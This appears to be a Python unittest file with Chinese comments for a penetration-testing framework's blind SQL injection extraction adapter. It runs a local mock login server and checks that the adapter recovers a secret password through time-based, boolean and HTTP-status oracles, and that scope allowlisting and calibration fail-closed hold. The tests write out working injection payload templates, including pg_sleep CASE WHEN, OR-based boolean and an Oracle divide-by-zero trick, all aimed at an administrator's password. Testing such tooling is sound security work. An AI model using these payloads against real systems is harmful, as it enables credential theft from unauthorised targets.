"""sqli-blind-extract 适配器测试：本地 mini-DB oracle 服务器（time/boolean 双模式）。

第十轮失败教训的武器化验收：time oracle 全链逐字符二分提取（含校准/测长/
findings/evidence 产出）、校准失败 fail-closed、boolean marker 提取、
requires_finding 利用级门控旗标、scope 白名单拒绝。

本地 http.server + threading 起 oracle（无外部依赖、无真实网络出站）：
SECRET 由服务端持有，适配器只能经二分 oracle 一位一位问出来——提取
成功即证明整条测量通道真实工作。time 模式响应体恒一致（只有时延差泄密，
真实 time-blind 语义）；boolean 模式真值含 "Welcome back"、假值含 "Invalid"。

时间预算：TRUE_SLEEP=0.25 + confirm_rounds=1，全链 ~100 请求 ≈ 14s，
整个套件 < 20s。no_proxy 环境变量让 127.0.0.1 直连（getproxies 走 env
路径短路 Windows 注册表代理），计时不受本机系统代理干扰。
"""

from __future__ import annotations

import http.server
import os
import re
import tempfile
import threading
import time
import unittest
from pathlib import Path
from unittest import mock
from urllib.parse import parse_qsl

from camty.adapters.base import RunContext
from camty.adapters.registry import REGISTRY
from camty.adapters.sqli_blind_extract import SqliBlindExtractAdapter
from camty.guardrail.audit import Audit
from camty.guardrail.scope import Scope, ScopeError

SECRET = "s3cr3tW0rd!"   # 大小写数字符号混合，11 字符
TRUE_SLEEP = 0.25         # oracle 真值时延（测试提速；默认 delay 3.0 的快跑版）

LENGTH_RE = re.compile(r"LENGTH\(\((SELECT password[^)]*)\)\) *<= *(\d+)")
ASCII_RE = re.compile(r"ASCII\((?:SUBSTRING|SUBSTR)\(\((SELECT password[^)]*)\), *(\d+), *1\)\) *<= *(\d+)")


class _OracleHandler(http.server.BaseHTTPRequestHandler):
    """mini-DB oracle：POST /login，body `user={PAYLOAD}&csrf=test`。

    解析 payload 里的三类表达式评估 mini-DB：校准（1=1/1=2）、
    LENGTH((SELECT password ...)) <= n、ASCII(SUBSTRING((...) ,pos,1)) <= code。
    time 模式：真值 sleep(TRUE_SLEEP) 再响应、假值立即响应，响应体恒一致
    （只有时间差泄密）；boolean 模式：真值含 true 文案、假值含 false 文案。
    """

    mode = "time"

    def do_POST(self):
        length = int(self.headers.get("Content-Length") or 0)
        raw = self.rfile.read(length).decode("utf-8", "replace")
        fields = dict(parse_qsl(raw, keep_blank_values=True))
        truth = self._evaluate(fields.get("user", ""))
        if _OracleHandler.mode == "boolean":
            body = "Welcome back, administrator" if truth else "Invalid username or password"
            status = 200
        elif _OracleHandler.mode == "status":
            body = "Internal Server Error" if truth else "Welcome to shop"
            status = 500 if truth else 200
        else:
            if truth:
                time.sleep(TRUE_SLEEP)
            body = "Invalid username or password"
            status = 200
        data = body.encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def _evaluate(self, payload: str) -> bool:
        if "1=1" in payload:
            return True
        if "1=2" in payload:
            return False
        match = LENGTH_RE.search(payload)
        if match:
            return len(SECRET) <= int(match.group(2))
        match = ASCII_RE.search(payload)
        if match:
            pos, code = int(match.group(2)), int(match.group(3))
            return pos <= len(SECRET) and ord(SECRET[pos - 1]) <= code
        return False   # 未知表达式按假（真实应用会忽略坏语法）

    def log_message(self, *args):
        pass


class TestSqliBlindExtract(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _OracleHandler)
        cls.port = cls.server.server_address[1]
        cls.thread = threading.Thread(target=cls.server.serve_forever, daemon=True)
        cls.thread.start()
        # 127.0.0.1 直连：getproxies() 走 env 路径（no_proxy 置位即短路注册表代理），
        # 计时不经本机系统代理，测试跨环境确定性。
        cls._env = mock.patch.dict(os.environ, {
            "no_proxy": "127.0.0.1,localhost",
            "NO_PROXY": "127.0.0.1,localhost",
        })
        cls._env.start()

    @classmethod
    def tearDownClass(cls):
        cls._env.stop()
        cls.server.shutdown()
        cls.server.server_close()

    def _ctx(self) -> RunContext:
        tmp = tempfile.mkdtemp(prefix="sqli_blind_")
        scope = Scope({"ips": ["127.0.0.1"], "min_interval_seconds": 0})
        return RunContext(scope, Audit(Path(tmp) / "audit.jsonl"), Path(tmp) / "evidence")

    def _args(self, **overrides) -> dict:
        base = {
            "finding_id": "F-001",
            "request": {
                "url": f"http://127.0.0.1:{self.port}/login",
                "method": "POST",
                "body_template": "user={PAYLOAD}&csrf=test",
            },
            "payload_template":
                "X'|| (SELECT CASE WHEN ({EXPR}) THEN pg_sleep({DELAY}) ELSE pg_sleep(0) END)-- ",
            "oracle": "time",
            "target_expr": "SELECT password FROM users WHERE username='administrator'",
            "max_len": 16,
            "delay": TRUE_SLEEP,
            "confirm_rounds": 1,
        }
        base.update(overrides)
        return base

    def test_time_oracle_full_extraction(self):
        """time oracle 全链：校准 → 测长 → 逐字符二分 → SECRET 逐位还原。"""
        result = SqliBlindExtractAdapter().run(self._args(), self._ctx())
        self.assertEqual(result.data["extracted"], SECRET)
        self.assertEqual(result.data["length"], len(SECRET))
        self.assertEqual(result.data["oracle"], "time")
        self.assertEqual(result.data["warnings"], [])
        self.assertGreater(result.data["requests_sent"], 50)   # 真跑了二分循环
        # findings：1 条 verified critical
        self.assertEqual(len(result.data["findings"]), 1)
        finding = result.data["findings"][0]
        self.assertEqual(finding["template"], "sqli/blind-extraction")
        self.assertEqual(finding["severity"], "critical")
        self.assertTrue(finding["verified"])
        self.assertIn(SECRET, finding["detail"])
        # evidence 落盘：全文含提取结果与请求统计
        self.assertTrue(result.evidence and Path(result.evidence).exists())
        text = Path(result.evidence).read_text(encoding="utf-8")
        self.assertIn(SECRET, text)
        self.assertIn("请求统计", text)
        self.assertIn("校准", text)

    def test_calibration_fail_closed(self):
        """校准失败 fail-closed：oracle 真值只睡 0.25s，适配器预期 3.0s → 报错、零 finding。"""
        result = SqliBlindExtractAdapter().run(self._args(delay=3.0), self._ctx())
        self.assertIn("校准", result.summary)
        self.assertIn("失败", result.summary)
        self.assertFalse(result.data.get("findings"))       # 零 finding
        self.assertIn("校准", result.data["error"])
        self.assertLessEqual(result.data["requests_sent"], 6)   # 校准即止，不进提取循环
        self.assertEqual(result.data["partial"], "")

    def test_boolean_oracle_extraction(self):
        """boolean oracle：marker 判真假，二分不变，提取成功。"""
        _OracleHandler.mode = "boolean"
        try:
            args = self._args(
                oracle="boolean",
                true_marker="Welcome back",
                false_marker="Invalid",
                payload_template="X' OR ({EXPR})-- ",
            )
            result = SqliBlindExtractAdapter().run(args, self._ctx())
        finally:
            _OracleHandler.mode = "time"
        self.assertEqual(result.data["extracted"], SECRET)
        self.assertEqual(result.data["oracle"], "boolean")
        self.assertEqual(len(result.data["findings"]), 1)
        self.assertTrue(result.data["findings"][0]["verified"])
        self.assertIn(SECRET, result.data["findings"][0]["detail"])

    def test_boolean_oracle_absence_marker_and_oracle_substr(self):
        """缺失型 boolean marker（false_marker 留空）+ Oracle SUBSTR 方言。"""
        _OracleHandler.mode = "boolean"
        try:
            args = self._args(
                oracle="boolean",
                true_marker="Welcome back",
                false_marker="",
                substr_fn="SUBSTR",
                payload_template="X' OR ({EXPR})-- ",
            )
            result = SqliBlindExtractAdapter().run(args, self._ctx())
        finally:
            _OracleHandler.mode = "time"
        self.assertEqual(result.data["extracted"], SECRET)
        self.assertEqual(result.data["oracle"], "boolean")

    def test_status_oracle_extraction(self):
        """status oracle：真值 HTTP 5xx、假值 200。"""
        _OracleHandler.mode = "status"
        try:
            args = self._args(
                oracle="status",
                payload_template="X'||(SELECT CASE WHEN ({EXPR}) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'",
                substr_fn="SUBSTR",
            )
            result = SqliBlindExtractAdapter().run(args, self._ctx())
        finally:
            _OracleHandler.mode = "time"
        self.assertEqual(result.data["extracted"], SECRET)
        self.assertEqual(result.data["oracle"], "status")

    def test_requires_finding_gate_flag(self):
        """盲注提取自带 oracle 校准（fail-closed），不再要求台账 finding_id。"""
        adapter = REGISTRY.get("sqli-blind-extract")
        self.assertIsNotNone(adapter)               # 注册在案
        self.assertIsInstance(adapter, SqliBlindExtractAdapter)
        self.assertEqual(adapter.name, "sqli-blind-extract")
        self.assertFalse(adapter.requires_finding)  # 自验证，不强制 finding_id
        self.assertTrue(adapter.requires_confirm)

    def test_scope_rejects_out_of_scope_target(self):
        """scope 校验：白名单外的域名直接拒绝，一个请求都不发（DNS 走 mock，无出站）。"""
        args = self._args()
        args["request"] = {
            "url": "http://out-of-scope.example.net/login",
            "method": "POST",
            "body_template": "user={PAYLOAD}&csrf=test",
        }
        with mock.patch(
            "camty.guardrail.scope.socket.getaddrinfo",
            side_effect=OSError("no dns in tests"),
        ):
            with self.assertRaises(ScopeError):
                SqliBlindExtractAdapter().run(args, self._ctx())
